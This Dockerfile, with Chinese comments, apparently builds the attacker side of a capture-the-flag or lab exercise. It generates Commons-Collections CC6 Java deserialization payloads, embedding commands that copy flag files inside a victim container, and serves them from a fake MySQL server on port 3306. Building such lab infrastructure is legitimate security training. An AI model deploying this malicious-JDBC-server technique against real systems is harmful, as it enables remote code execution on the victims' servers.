# =============================================================================
#  攻击者镜像：两阶段
#  stage 1 用 JDK 8 把 CC6 序列化对象生成好（命令在受害者容器里执行）
#  stage 2 只留一个 Python 3 运行时跑伪造 MySQL 服务端
# =============================================================================

FROM eclipse-temurin:8-jdk AS gen

WORKDIR /gen
RUN curl -fsSL --retry 3 -o cc.jar \
      "https://repo1.maven.org/maven2/commons-collections/commons-collections/3.1/commons-collections-3.1.jar" \
    || curl -fsSL --retry 3 -o cc.jar \
      "https://maven.aliyun.com/repository/public/commons-collections/commons-collections/3.1/commons-collections-3.1.jar"

COPY Cc6Gen.java .
RUN javac -encoding UTF-8 -cp cc.jar Cc6Gen.java \
 && java -cp .:cc.jar Cc6Gen 'cat /flag_l1 > /app/out/l1.txt' | base64 -d > payload8.bin \
 && java -cp .:cc.jar Cc6Gen 'cat /flag_l2 > /app/out/l2.txt' | base64 -d > payload5.bin \
 && test -s payload8.bin && test -s payload5.bin

FROM python:3.12-alpine

WORKDIR /app
COPY --from=gen /gen/payload8.bin /app/payload8.bin
COPY --from=gen /gen/payload5.bin /app/payload5.bin
COPY fake_mysql.py /app/fake_mysql.py

EXPOSE 3306
CMD ["python3", "/app/fake_mysql.py"]
